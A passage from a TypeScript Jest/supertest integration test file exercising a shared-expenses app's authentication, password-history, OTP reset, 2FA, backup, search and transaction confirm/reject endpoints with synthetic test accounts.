        transactions: [{ id: `tx_reg_${gridTs}`, originalAmount: 100, signedAmount: 100, originalCurrency: 'USD' }],
      });
      expect(backupRes.status).toBe(200);
      expect(backupRes.body.success).toBe(true);

      // Suggestion 7: Session Token Validation (/api/auth/validate-session)
      const newSessionLogin = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'ResetDone#RegPass2026!',
      });
      const currentToken = newSessionLogin.body.token;
      const validCurrentSession = await request(server).post('/api/auth/validate-session').set('Authorization', `Bearer ${currentToken}`);
      expect(validCurrentSession.status).toBe(200);
      expect(validCurrentSession.body.valid).toBe(true);

      const badSession = await request(server).post('/api/auth/validate-session');
      expect(badSession.status).toBe(401);

      // Suggestion 8: User Directory Discovery (/api/users/search)
      const searchRes = await request(server).get(`/api/users/search?q=${encodeURIComponent(regGridUser.username)}`);
      expect(searchRes.status).toBe(200);
      expect(searchRes.body.users.some((u: any) => u.username === regGridUser.username)).toBe(true);
    });

    it('WAY 2: executes full lifecycle, profile update, password change & reset, 2FA, vault backup, session & search on sub-account created via Accounts List', async () => {
      const subGridUser = {
        id: `acc_jest_grid_sub_${gridTs}`,
        name: 'Initial Sub Name',
        username: `jest_grid_sub_${gridSfx}`,
        email: `jest_grid_sub_${gridTs}@fairshare-test.org`,
        password: 'Grid#SubPass2026!',
        mode: 'ONLINE' as const,
      };
      const subGridSync = await request(server).post('/api/sync/accounts').send({
        userId: `owner_jest_grid_${gridTs}`,
        accounts: [subGridUser],
      });
      expect(subGridSync.status).toBe(200);

      // Profile Update (name vs username)
      const updSubProf = await request(server).post('/api/auth/update-profile').send({
        userId: subGridUser.id,
        username: subGridUser.username,
        name: 'Updated Sub Display Name',
        phone: '+96170333444',
        age: 32,
        avatarColor: 'from-emerald-500 to-teal-600',
      });
      expect(updSubProf.status).toBe(200);
      expect(updSubProf.body.user.name).toBe('Updated Sub Display Name');
      expect(updSubProf.body.user.username).toBe(subGridUser.username);

      // Login via username and email
      const subGridLogU = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: subGridUser.password,
      });
      expect(subGridLogU.status).toBe(200);
      const subGridLogE = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.email,
        password: subGridUser.password,
      });
      expect(subGridLogE.status).toBe(200);

      // Suggestion 1: Direct Password Change for sub-account
      const wrongOldPassRes = await request(server).post('/api/auth/change-password').send({
        userId: subGridUser.id,
        username: subGridUser.username,
        email: subGridUser.email,
        oldPassword: 'WrongOldPassword123!',
        newPassword: 'BrandNew#SubPass2026!',
        confirmPassword: 'BrandNew#SubPass2026!',
      });
      expect(wrongOldPassRes.status).toBe(401);

      const validPassRes = await request(server).post('/api/auth/change-password').send({
        userId: subGridUser.id,
        username: subGridUser.username,
        email: subGridUser.email,
        oldPassword: subGridUser.password,
        newPassword: 'BrandNew#SubPass2026!',
        confirmPassword: 'BrandNew#SubPass2026!',
      });
      expect(validPassRes.status).toBe(200);
      expect(validPassRes.body.success).toBe(true);

      const failOldLogin = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: subGridUser.password,
      });
      expect(failOldLogin.status).toBe(401);

      const succNewLogin = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: 'BrandNew#SubPass2026!',
      });
      expect(succNewLogin.status).toBe(200);

      // Password History Guard for Sub-Account: Reusing recent password (in last 3) is strictly rejected (HTTP 400)
      const reuseHistW2 = await request(server).post('/api/auth/change-password').send({
        userId: subGridUser.id,
        username: subGridUser.username,
        email: subGridUser.email,
        oldPassword: 'BrandNew#SubPass2026!',
        newPassword: subGridUser.password, // Reusing previous password
        confirmPassword: subGridUser.password,
      });
      expect(reuseHistW2.status).toBe(400);
      expect(reuseHistW2.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Suggestion 2: Password Reset via Email OTP for sub-account
      const verOtp = await request(server).post('/api/auth/send-verification-otp').send({ email: subGridUser.email, userId: subGridUser.id });
      const verCode = await fetchTestOtp(subGridUser.email, verOtp.body?.code);
      await request(server).post('/api/auth/confirm-verify-email-otp').send({ email: subGridUser.email, userId: subGridUser.id, otp: verCode });

      await request(server).post('/api/test/reset');
      const resetOtpRes = await request(server).post('/api/auth/send-reset-otp').send({ email: subGridUser.email, userId: subGridUser.id });
      expect(resetOtpRes.status).toBe(200);
      const resetCode = await fetchTestOtp(subGridUser.email, resetOtpRes.body?.code);
      expect(resetCode).toBeTruthy();

      const resetConfirmRes = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: subGridUser.email,
        userId: subGridUser.id,
        otp: resetCode,
        newPassword: 'ResetDone#SubPass2026!',
        confirmPassword: 'ResetDone#SubPass2026!',
      });
      expect(resetConfirmRes.status).toBe(200);

      // Verify old password before reset is strictly rejected (HTTP 401)
      const failOldAfterResetW2 = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: 'BrandNew#SubPass2026!',
      });
      expect(failOldAfterResetW2.status).toBe(401);

      const loginAfterReset = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: 'ResetDone#SubPass2026!',
      });
      expect(loginAfterReset.status).toBe(200);
      const subCurrentToken = loginAfterReset.body.token;

      // Password History Guard on Reset OTP for Sub-Account: Reusing recent password is rejected (HTTP 400)
      await request(server).post('/api/test/reset');
      const rstHistOtpW2 = await request(server).post('/api/auth/send-reset-otp').send({ email: subGridUser.email, userId: subGridUser.id });
      const rstHistCodeW2 = await fetchTestOtp(subGridUser.email, rstHistOtpW2.body?.code);
      const reuseResetHistW2 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: subGridUser.email,
        userId: subGridUser.id,
        otp: rstHistCodeW2,
        newPassword: 'BrandNew#SubPass2026!', // in last 3 history!
        confirmPassword: 'BrandNew#SubPass2026!',
      });
      expect(reuseResetHistW2.status).toBe(400);
      expect(reuseResetHistW2.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Suggestion 3: 2FA / TOTP Lifecycle for sub-account (Setup, Enable, Login Check, Disable)
      const subTotp = await request(server).post('/api/auth/2fa/setup').set('x-bypass-cooldown', 'true').send({ userId: subGridUser.id });
      expect(subTotp.status).toBe(200);
      expect(subTotp.body.secret).toBeTruthy();

      const subEnable2fa = await request(server).post('/api/auth/2fa/enable').set('x-bypass-cooldown', 'true').send({
        userId: subGridUser.id,
        secret: subTotp.body.secret,
        totpCode: computeTestTotpCode(subTotp.body.secret, -1),
      });
      expect(subEnable2fa.status).toBe(200);
      expect(subEnable2fa.body.twoFactorEnabled).toBe(true);

      const subChallengeLogin = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: 'ResetDone#SubPass2026!',
      });
      expect(subChallengeLogin.body.requires2FA).toBe(true);

      const subTotpLogin = await request(server).post('/api/auth/login').send({
        identifier: subGridUser.username,
        password: 'ResetDone#SubPass2026!',
        totpCode: computeTestTotpCode(subTotp.body.secret, 0),
      });
      expect(subTotpLogin.status).toBe(200);
      expect(subTotpLogin.body.success).toBe(true);

      const disable2fa = await request(server).post('/api/auth/2fa/disable').set('x-bypass-cooldown', 'true').send({
        userId: subGridUser.id,
        password: 'ResetDone#SubPass2026!',
        totpCode: computeTestTotpCode(subTotp.body.secret, 1),
      });
      expect(disable2fa.status).toBe(200);
      expect(disable2fa.body.success).toBe(true);
      expect(disable2fa.body.twoFactorEnabled).toBe(false);

      // Suggestion 4: Cloud Vault Ledger Backup (/api/sync/backup)
      const backupRes = await request(server).post('/api/sync/backup').send({
        userId: subGridUser.id,
        mode: 'ONLINE',
        walletCash: 2800,
        currency: 'USD',
        contacts: [{ id: 'sc1', name: 'Partner B', netBalanceUSD: 250 }],
        transactions: [{ id: `tx_sub_${gridTs}`, originalAmount: 250, signedAmount: 250, originalCurrency: 'USD' }],
      });
      expect(backupRes.status).toBe(200);
      expect(backupRes.body.success).toBe(true);

      // Suggestion 7: Session Token Validation
      const validCurrentSession = await request(server).post('/api/auth/validate-session').set('Authorization', `Bearer ${subCurrentToken}`);
      expect(validCurrentSession.status).toBe(200);
      expect(validCurrentSession.body.valid).toBe(true);

      // Suggestion 8: User Directory Discovery
      const searchRes = await request(server).get(`/api/users/search?q=${encodeURIComponent(subGridUser.username)}`);
      expect(searchRes.status).toBe(200);
      expect(searchRes.body.users.some((u: any) => u.username === subGridUser.username)).toBe(true);
    });

    it('WAY 3: executes bilateral interactions, financial resolution (CONFIRM/REJECT/Immutable Guard), password isolation, 2FA uniqueness & vault backup between Sub-Account A and Sub-Account B (both in Accounts List)', async () => {
      const subA = {
        id: `acc_sub3a_${gridTs}`,
        name: 'Shared Sub Display Name',
        username: `sub3a_${gridSfx}`,
        email: `sub3a_${gridTs}@fairshare-test.org`,
        password: 'SubPass3A!2026',
        mode: 'ONLINE' as const,
      };
      const subB = {
        id: `acc_sub3b_${gridTs}`,
        name: 'Shared Sub Display Name', // Exact same display name!
        username: `sub3b_${gridSfx}`,
        email: `sub3b_${gridTs}@fairshare-test.org`,
        password: 'SubPass3B!2026',
        mode: 'ONLINE' as const,
      };

      const syncA = await request(server).post('/api/sync/accounts').send({
        userId: `owner_grid_3a_${gridTs}`,
        accounts: [subA],
      });
      expect(syncA.status).toBe(200);

      const syncB = await request(server).post('/api/sync/accounts').send({
        userId: `owner_grid_3b_${gridTs}`,
        accounts: [subB],
      });
      expect(syncB.status).toBe(200);

      // Both log in independently by username despite sharing display name
      const logA = await request(server).post('/api/auth/login').send({ identifier: subA.username, password: subA.password });
      expect(logA.status).toBe(200);
      expect(logA.body.user.username).toBe(subA.username);

      const logB = await request(server).post('/api/auth/login').send({ identifier: subB.username, password: subB.password });
      expect(logB.status).toBe(200);
      expect(logB.body.user.username).toBe(subB.username);

      // Suggestion 1: Independent Direct Password Changes
      const changePassA = await request(server).post('/api/auth/change-password').send({
        userId: subA.id,
        username: subA.username,
        email: subA.email,
        oldPassword: subA.password,
        newPassword: 'BrandNew#Sub3APass!',
        confirmPassword: 'BrandNew#Sub3APass!',
      });
      expect(changePassA.status).toBe(200);

      const changePassB = await request(server).post('/api/auth/change-password').send({
        userId: subB.id,
        username: subB.username,
        email: subB.email,
        oldPassword: subB.password,
        newPassword: 'BrandNew#Sub3BPass!',
        confirmPassword: 'BrandNew#Sub3BPass!',
      });
      expect(changePassB.status).toBe(200);

      // Cross-login protection: Sub A cannot log in with Sub B's password
      const crossLogFail = await request(server).post('/api/auth/login').send({
        identifier: subA.username,
        password: 'BrandNew#Sub3BPass!',
      });
      expect(crossLogFail.status).toBe(401);

      // Verify old passwords strictly fail login with 401 Unauthorized
      const failOldLogA = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subA.username,
        password: subA.password,
      });
      expect(failOldLogA.status).toBe(401);
      const failOldLogB = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subB.username,
        password: subB.password,
      });
      expect(failOldLogB.status).toBe(401);

      // Both log in with their respective new passwords
      const succLogA = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subA.username, password: 'BrandNew#Sub3APass!' });
      expect(succLogA.status).toBe(200);
      const succLogB = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subB.username, password: 'BrandNew#Sub3BPass!' });
      expect(succLogB.status).toBe(200);

      // Way 3 - Suggestion 2: Password Reset via Email OTP for Sub A
      const verOtpA = await request(server).post('/api/auth/send-verification-otp').set('x-bypass-cooldown', 'true').send({ email: subA.email, userId: subA.id });
      const verCodeA = await fetchTestOtp(subA.email, verOtpA.body?.code);
      await request(server).post('/api/auth/confirm-verify-email-otp').set('x-bypass-cooldown', 'true').send({ email: subA.email, userId: subA.id, otp: verCodeA });

      const resetOtpResA = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: subA.email, userId: subA.id });
      expect(resetOtpResA.status).toBe(200);
      const resetCodeA = await fetchTestOtp(subA.email, resetOtpResA.body?.code);
      expect(resetCodeA).toBeTruthy();

      const resetConfirmResA = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: subA.email,
        userId: subA.id,
        otp: resetCodeA,
        newPassword: 'ResetDone#Sub3APass!',
        confirmPassword: 'ResetDone#Sub3APass!',
      });
      expect(resetConfirmResA.status).toBe(200);

      // Verify login with old password fails (401) and new reset password succeeds (200)
      const failResetOldA = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subA.username, password: 'BrandNew#Sub3APass!' });
      expect(failResetOldA.status).toBe(401);
      const succResetNewA = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subA.username, password: 'ResetDone#Sub3APass!' });
      expect(succResetNewA.status).toBe(200);

      // Password History Guard on Reset OTP for Sub A: Reusing recent password is rejected (HTTP 400)
      await request(server).post('/api/test/reset');
      const rstHistOtp3A = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: subA.email, userId: subA.id });
      const rstHistCode3A = await fetchTestOtp(subA.email, rstHistOtp3A.body?.code);
      const reuseResetHist3A = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: subA.email,
        userId: subA.id,
        otp: rstHistCode3A,
        newPassword: 'BrandNew#Sub3APass!', // in last 3 history!
        confirmPassword: 'BrandNew#Sub3APass!',
      });
      expect(reuseResetHist3A.status).toBe(400);
      expect(reuseResetHist3A.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Way 3 - Suggestion 2 (Part B): Password Reset via Email OTP for Sub B
      const verOtpB = await request(server).post('/api/auth/send-verification-otp').set('x-bypass-cooldown', 'true').send({ email: subB.email, userId: subB.id });
      const verCodeB = await fetchTestOtp(subB.email, verOtpB.body?.code);
      await request(server).post('/api/auth/confirm-verify-email-otp').set('x-bypass-cooldown', 'true').send({ email: subB.email, userId: subB.id, otp: verCodeB });

      const resetOtpResB = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: subB.email, userId: subB.id });
      expect(resetOtpResB.status).toBe(200);
      const resetCodeB = await fetchTestOtp(subB.email, resetOtpResB.body?.code);
      expect(resetCodeB).toBeTruthy();

      const resetConfirmResB = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: subB.email,
        userId: subB.id,
        otp: resetCodeB,
        newPassword: 'ResetDone#Sub3BPass!',
        confirmPassword: 'ResetDone#Sub3BPass!',
      });
      expect(resetConfirmResB.status).toBe(200);

      // Verify Sub B old password fails (401) and new reset password succeeds (200)
      const failResetOldB = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subB.username, password: 'BrandNew#Sub3BPass!' });
      expect(failResetOldB.status).toBe(401);
      const succResetNewB = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subB.username, password: 'ResetDone#Sub3BPass!' });
      expect(succResetNewB.status).toBe(200);

      // Password History Guard on Reset OTP for Sub B: Reusing recent password is rejected (HTTP 400)
      await request(server).post('/api/test/reset');
      const rstHistOtp3B = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: subB.email, userId: subB.id });
      const rstHistCode3B = await fetchTestOtp(subB.email, rstHistOtp3B.body?.code);
      const reuseResetHist3B = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: subB.email,
        userId: subB.id,
        otp: rstHistCode3B,
        newPassword: 'BrandNew#Sub3BPass!', // in last 3 history!
        confirmPassword: 'BrandNew#Sub3BPass!',
      });
      expect(reuseResetHist3B.status).toBe(400);
      expect(reuseResetHist3B.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Suggestion 3: 2FA Setup, Enable & Disable strictly isolated and unique between Sub A & Sub B
      const totpA = await request(server).post('/api/auth/2fa/setup').set('x-bypass-cooldown', 'true').send({ userId: subA.id });
      const totpB = await request(server).post('/api/auth/2fa/setup').set('x-bypass-cooldown', 'true').send({ userId: subB.id });
      expect(totpA.status).toBe(200);
      expect(totpB.status).toBe(200);
      expect(totpA.body.secret).not.toBe(totpB.body.secret);

      const enableA = await request(server).post('/api/auth/2fa/enable').set('x-bypass-cooldown', 'true').send({
        userId: subA.id,
        secret: totpA.body.secret,
        totpCode: computeTestTotpCode(totpA.body.secret),
      });
      expect(enableA.status).toBe(200);
      const loginSubAChallenge = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subA.username,
        password: 'ResetDone#Sub3APass!',
      });
      expect(loginSubAChallenge.body.requires2FA).toBe(true);
      const loginSubBStillNo2fa = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subB.username,
        password: 'ResetDone#Sub3BPass!',
      });
      expect(loginSubBStillNo2fa.status).toBe(200);
      expect(loginSubBStillNo2fa.body.requires2FA).not.toBe(true);
      await request(server).post('/api/auth/2fa/disable').set('x-bypass-cooldown', 'true').send({
        userId: subA.id,
        password: 'ResetDone#Sub3APass!',
      });

      // Suggestion 4: Isolated Cloud Vault Ledger Backups
      const backupA = await request(server).post('/api/sync/backup').send({
        userId: subA.id,
        walletCash: 1250,
        currency: 'USD',
        contacts: [],
        transactions: [],
      });
      expect(backupA.status).toBe(200);

      const backupB = await request(server).post('/api/sync/backup').send({
        userId: subB.id,
        walletCash: 7800,
        currency: 'USD',
        contacts: [],
        transactions: [],
      });
      expect(backupB.status).toBe(200);

      // Suggestion 6: Financial Resolution Matrix (CONFIRM, REJECT, and Immutable Guard)
      await verifyTestUserOtp(subA.email, subA.id);
      await verifyTestUserOtp(subB.email, subB.id);
      await ensureFriends(subA, subB);
      // Transaction 1: Sub A ➡️ Sub B (CONFIRMED)
      const txId1 = `tx_sub3a_sub3b_conf_${gridTs}`;
      const createTx1 = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subA.id,
          senderUsername: subA.username,
          senderName: subA.name,
          targetUsername: subB.username,
          transaction: {
            id: txId1,
            originalAmount: 150,
            signedAmount: 150,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Sub A to Sub B transaction 1',
          },
        });
      expect(createTx1.status).toBe(200);

      const confTx1 = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: subB.username,
        senderUsername: subA.username,
        actionType: 'CONFIRM',
        transactionId: txId1,
        amount: 150,
        currency: 'USD',
      });
      expect(confTx1.status).toBe(200);
      expect(confTx1.body.finalStatus).toBe('CONFIRMED');

      // Transaction 2: Sub A ➡️ Sub B (REJECTED by Sub B)
      const txId2 = `tx_sub3a_sub3b_rej_${gridTs}`;
      const createTx2 = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subA.id,
          senderUsername: subA.username,
          senderName: subA.name,
          targetUsername: subB.username,
          transaction: {
            id: txId2,
            originalAmount: 75,
            signedAmount: 75,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Sub A to Sub B transaction 2',
          },
        });
      expect(createTx2.status).toBe(200);

      const rejTx2 = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: subB.username,
        senderUsername: subA.username,
        actionType: 'REJECT',
        transactionId: txId2,
        amount: 75,
        currency: 'USD',
        reason: 'Incorrect amount billed',
      });
      expect(rejTx2.status).toBe(200);
      expect(rejTx2.body.finalStatus).toBe('REJECTED');

      // Immutable Guard: Attempt to reject already CONFIRMED tx1 is rejected with 403
      const failRejConfTx = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: subB.username,
        senderUsername: subA.username,
        actionType: 'REJECT',
        transactionId: txId1,
        amount: 150,
        currency: 'USD',
      });
      expect([403, 409]).toContain(failRejConfTx.status);

      // Suggestion 8: User Directory Search with identical display name
      const searchSub = await request(server).get('/api/users/search?q=Shared%20Sub');
      expect(searchSub.status).toBe(200);
      const matches = searchSub.body.users.filter((u: any) => u.name === 'Shared Sub Display Name');
      expect(matches.length).toBeGreaterThanOrEqual(2);
      expect(matches.some((u: any) => u.username === subA.username)).toBe(true);
      expect(matches.some((u: any) => u.username === subB.username)).toBe(true);
    });

    it('WAY 4: executes cross-origin bilateral financial transactions (CONFIRM/REJECT/Immutable Guard), password isolation, 2FA isolation, vault backup & directory search between New Reg and Accounts List Sub-Account', async () => {
      const regUser = {
        username: `reg4_${gridSfx}`,
        name: 'Reg Cross User',
        email: `reg4_${gridTs}@fairshare-test.org`,
        password: 'PassReg4!2026',
      };
      const regRes = await request(server).post('/api/auth/register-init').send(regUser);
      expect([200, 201]).toContain(regRes.status);
      const regId = regRes.body.user.id;

      const subUser = {
        id: `acc_sub4_${gridTs}`,
        name: 'Sub Cross User',
        username: `sub4_${gridSfx}`,
        email: `sub4_${gridTs}@fairshare-test.org`,
        password: 'PassSub4!2026',
        mode: 'ONLINE' as const,
      };
      const subSync = await request(server).post('/api/sync/accounts').send({
        userId: `owner_grid_4_${gridTs}`,
        accounts: [subUser],
      });
      expect(subSync.status).toBe(200);

      // Suggestion 1: Cross-Origin Password Updates without interference
      const changePassReg = await request(server).post('/api/auth/change-password').send({
        userId: regId,
        username: regUser.username,
        email: regUser.email,
        oldPassword: regUser.password,
        newPassword: 'BrandNew#Reg4Pass!',
        confirmPassword: 'BrandNew#Reg4Pass!',
      });
      expect(changePassReg.status).toBe(200);

      const changePassSub = await request(server).post('/api/auth/change-password').send({
        userId: subUser.id,
        username: subUser.username,
        email: subUser.email,
        oldPassword: subUser.password,
        newPassword: 'BrandNew#Sub4Pass!',
        confirmPassword: 'BrandNew#Sub4Pass!',
      });
      expect(changePassSub.status).toBe(200);

      // Verify old passwords strictly fail login with 401 Unauthorized
      const failOldReg = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: regUser.username,
        password: regUser.password,
      });
      expect(failOldReg.status).toBe(401);
      const failOldSub = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser.username,
        password: subUser.password,
      });
      expect(failOldSub.status).toBe(401);

      // Both log in with their respective updated passwords
      const logRegSucc = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: regUser.username, password: 'BrandNew#Reg4Pass!' });
      expect(logRegSucc.status).toBe(200);
      const logSubSucc = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subUser.username, password: 'BrandNew#Sub4Pass!' });
      expect(logSubSucc.status).toBe(200);

      // Way 4 - Suggestion 2: Password Reset via Email OTP for Reg User
      const verOtpReg4 = await request(server).post('/api/auth/send-verification-otp').set('x-bypass-cooldown', 'true').send({ email: regUser.email, userId: regId });
      const verCodeReg4 = await fetchTestOtp(regUser.email, verOtpReg4.body?.code);
      await request(server).post('/api/auth/confirm-verify-email-otp').set('x-bypass-cooldown', 'true').send({ email: regUser.email, userId: regId, otp: verCodeReg4 });

      const resetOtpReg4 = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: regUser.email, userId: regId });
      expect(resetOtpReg4.status).toBe(200);
      const resetCodeReg4 = await fetchTestOtp(regUser.email, resetOtpReg4.body?.code);
      expect(resetCodeReg4).toBeTruthy();

      const resetConfirmReg4 = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: regUser.email,
        userId: regId,
        otp: resetCodeReg4,
        newPassword: 'ResetDone#Reg4Pass!',
        confirmPassword: 'ResetDone#Reg4Pass!',
      });
      expect(resetConfirmReg4.status).toBe(200);

      // Verify old password before reset fails (401) and new reset password succeeds (200)
      const failResetOldReg4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: regUser.username, password: 'BrandNew#Reg4Pass!' });
      expect(failResetOldReg4.status).toBe(401);
      const succResetNewReg4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: regUser.username, password: 'ResetDone#Reg4Pass!' });
      expect(succResetNewReg4.status).toBe(200);

      // Password History Guard on Reset OTP for Reg User: Reusing recent password is rejected (HTTP 400)
      await request(server).post('/api/test/reset');
      const rstHistOtp4Reg = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: regUser.email, userId: regId });
      const rstHistCode4Reg = await fetchTestOtp(regUser.email, rstHistOtp4Reg.body?.code);
      const reuseResetHist4Reg = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: regUser.email,
        userId: regId,
        otp: rstHistCode4Reg,
        newPassword: 'BrandNew#Reg4Pass!', // in last 3 history!
        confirmPassword: 'BrandNew#Reg4Pass!',
      });
      expect(reuseResetHist4Reg.status).toBe(400);
      expect(reuseResetHist4Reg.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Way 4 - Suggestion 2 (Part B): Password Reset via Email OTP for Sub-Account User
      const verOtpSub4 = await request(server).post('/api/auth/send-verification-otp').set('x-bypass-cooldown', 'true').send({ email: subUser.email, userId: subUser.id });
      const verCodeSub4 = await fetchTestOtp(subUser.email, verOtpSub4.body?.code);
      await request(server).post('/api/auth/confirm-verify-email-otp').set('x-bypass-cooldown', 'true').send({ email: subUser.email, userId: subUser.id, otp: verCodeSub4 });

      const resetOtpSub4 = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: subUser.email, userId: subUser.id });
      expect(resetOtpSub4.status).toBe(200);
      const resetCodeSub4 = await fetchTestOtp(subUser.email, resetOtpSub4.body?.code);
      expect(resetCodeSub4).toBeTruthy();

      const resetConfirmSub4 = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: subUser.email,
        userId: subUser.id,
        otp: resetCodeSub4,
        newPassword: 'ResetDone#Sub4Pass!',
        confirmPassword: 'ResetDone#Sub4Pass!',
      });
      expect(resetConfirmSub4.status).toBe(200);

      // Verify Sub User old password fails (401) and new reset password succeeds (200)
      const failResetOldSub4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subUser.username, password: 'BrandNew#Sub4Pass!' });
      expect(failResetOldSub4.status).toBe(401);
      const succResetNewSub4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: subUser.username, password: 'ResetDone#Sub4Pass!' });
      expect(succResetNewSub4.status).toBe(200);

      // Password History Guard on Reset OTP for Sub User: Reusing recent password is rejected (HTTP 400)
      await request(server).post('/api/test/reset');
      const rstHistOtp4Sub = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: subUser.email, userId: subUser.id });
      const rstHistCode4Sub = await fetchTestOtp(subUser.email, rstHistOtp4Sub.body?.code);
      const reuseResetHist4Sub = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
        email: subUser.email,
        userId: subUser.id,
        otp: rstHistCode4Sub,
        newPassword: 'BrandNew#Sub4Pass!', // in last 3 history!
        confirmPassword: 'BrandNew#Sub4Pass!',
      });
      expect(reuseResetHist4Sub.status).toBe(400);
      expect(reuseResetHist4Sub.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Suggestion 4: Cross-Origin Cloud Vault Ledger Backups
      const backupReg = await request(server).post('/api/sync/backup').set('x-bypass-cooldown', 'true').send({
        userId: regId,
        walletCash: 9900,
        currency: 'USD',
        contacts: [],
        transactions: [],
      });
      expect(backupReg.status).toBe(200);

      const backupSub = await request(server).post('/api/sync/backup').set('x-bypass-cooldown', 'true').send({
        userId: subUser.id,
        walletCash: 6400,
        currency: 'USD',
        contacts: [],
        transactions: [],
      });
      expect(backupSub.status).toBe(200);

      // Suggestion 6: Financial Resolutions (CONFIRM, REJECT, and Immutable Guard)
      await verifyTestUserOtp(regUser.email, regId);
      await verifyTestUserOtp(subUser.email, subUser.id);
      await ensureFriends({ id: regId, username: regUser.username }, subUser);
      // A. New Reg ➡️ Sub-Account (CONFIRMED)
      const reg2subId = `tx_reg2sub_jest_${gridTs}`;
      const createReg2Sub = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: regId,
          senderUsername: regUser.username,
          senderName: regUser.name,
          targetUsername: subUser.username,
          transaction: {
            id: reg2subId,
            originalAmount: 220,
            signedAmount: 220,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'New Reg to Sub-Account transaction',
          },
        });
      expect(createReg2Sub.status).toBe(200);

      const confReg2Sub = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: subUser.username,
        senderUsername: regUser.username,
        actionType: 'CONFIRM',
        transactionId: reg2subId,
        amount: 220,
        currency: 'USD',
      });
      expect(confReg2Sub.status).toBe(200);
      expect(confReg2Sub.body.finalStatus).toBe('CONFIRMED');

      // B. Sub-Account ➡️ New Reg (CONFIRMED)
      const sub2regId = `tx_sub2reg_jest_${gridTs}`;
      const createSub2Reg = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subUser.id,
          senderUsername: subUser.username,
          senderName: subUser.name,
          targetUsername: regUser.username,
          transaction: {
            id: sub2regId,
            originalAmount: 95,
            signedAmount: 95,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Sub-Account to New Reg transaction',
          },
        });
      expect(createSub2Reg.status).toBe(200);

      const confSub2Reg = await request(server).post('/api/transactions/respond-online').set('x-bypass-cooldown', 'true').send({
        responderUsername: regUser.username,
        senderUsername: subUser.username,
        actionType: 'CONFIRM',
        transactionId: sub2regId,
        amount: 95,
        currency: 'USD',
      });
      expect(confSub2Reg.status).toBe(200);
